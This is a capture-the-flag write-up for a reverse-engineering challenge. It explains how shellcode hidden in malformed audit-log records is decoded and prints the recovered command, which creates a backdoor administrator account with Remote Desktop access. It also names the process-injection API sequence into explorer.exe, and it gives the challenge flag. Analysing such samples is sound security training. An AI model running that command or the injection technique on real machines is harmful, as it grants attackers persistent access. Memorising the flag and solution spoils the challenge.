# CorpSyncAudit — Writeup

**Challenge**: Reverse Engineering
**Format**: PE64 Windows executable
**Flag**: `HTB{d473_71m3_4nd_64ckd00r5}`

---

## Overview

CorpSyncAudit disguises an encoded payload as replication audit logs. Most archived logs are normal, but one contains 99 malformed records. The timestamp and region fields in those records encode a 396-byte shellcode payload, which ultimately contains the flag as a Base64-encoded Windows account password.

## Initial Triage

The executable contains strings encrypted with the repeating key:

```text
9f 50 66 20
```

Decrypting them shows code that connects to `127.0.0.1:4445`, sends `SYNC_TEST`, and receives a JSON replication baseline.

The supplied archive contains 33 logs:

- 32 normal logs with seven records each
- One anomalous log with 99 records and impossible field values

The anomalous file is:

```text
artifacts/rev_CorpSyncAudit/logs/sync_20260412_192364.log
```

Its unusual years, incorrect weekdays, region values, and impossible timestamp fields are intentional encoding carriers.

## Record Decoder

`FUN_140003215` converts each anomalous record into four bytes. With 99 records, this produces exactly 396 bytes.

Each record provides:

- Weekday, mapped from Monday through Sunday to `1..7`
- Day, month, and year
- Hour, minute, and second
- Region name

The region name is mapped to an index through a custom case-normalized FNV-derived hash and the table at `0x14001d680`. The five bits of the region index control conditional field transformations:

```text
bit 0: hour   XOR 0x0c
bit 1: minute XOR 0x1e
bit 2: second XOR 0x1e
bit 3: day    XOR 0x10
bit 4: month  XOR 0x06
```

The transformed values are packed into a 32-bit word:

```python
v = (
    (month << 6)
    | (hour << 27)
    | (minute << 21)
    | (second << 15)
    | (day << 10)
    | (year - 1990)
)
```

The four big-endian bytes of this word are then XORed with the numeric weekday value.

## Runtime Fingerprint

The packed stream is protected with a second XOR key calculated by `FUN_140001a5a`:

```text
0x27
XOR GetLastError()        = 2
XOR IDTR limit           = 0x0ffd
XOR loop accumulator     = 0xf07ec97c
XOR tick delta           = 0
```

This produces:

```text
0xf07ec6a4
```

The critical implementation detail is byte order. The fingerprint is applied bytewise in big-endian order:

```text
f0 7e c6 a4
```

Treating it as a little-endian 32-bit XOR produces garbage. Applying the bytes correctly reveals a standard x64 msfvenom-style shellcode prefix:

```text
fc 48 83 e4 f0 e8 c0 00 ...
```

## Payload and Flag

The decoded shellcode contains this command:

```cmd
net user backup_admin SFRCe2Q0NzNfNzFtM180bmRfNjRja2QwMHI1fQ== /add && net localgroup "Remote Desktop Users" backup_admin /add
```

The account password is Base64. Decoding it gives:

```text
HTB{d473_71m3_4nd_64ckd00r5}
```

The shellcode is injected into `explorer.exe` through the familiar sequence `OpenProcess`, `VirtualAllocEx`, `WriteProcessMemory`, and `CreateRemoteThread`.

## Solver

The full parser and decoder are saved as:

```text
artifacts/solver_field_decode.py
```

Running it reconstructs all 396 shellcode bytes, locates the Base64 string, decodes the flag, and writes `artifacts/flag.txt`.
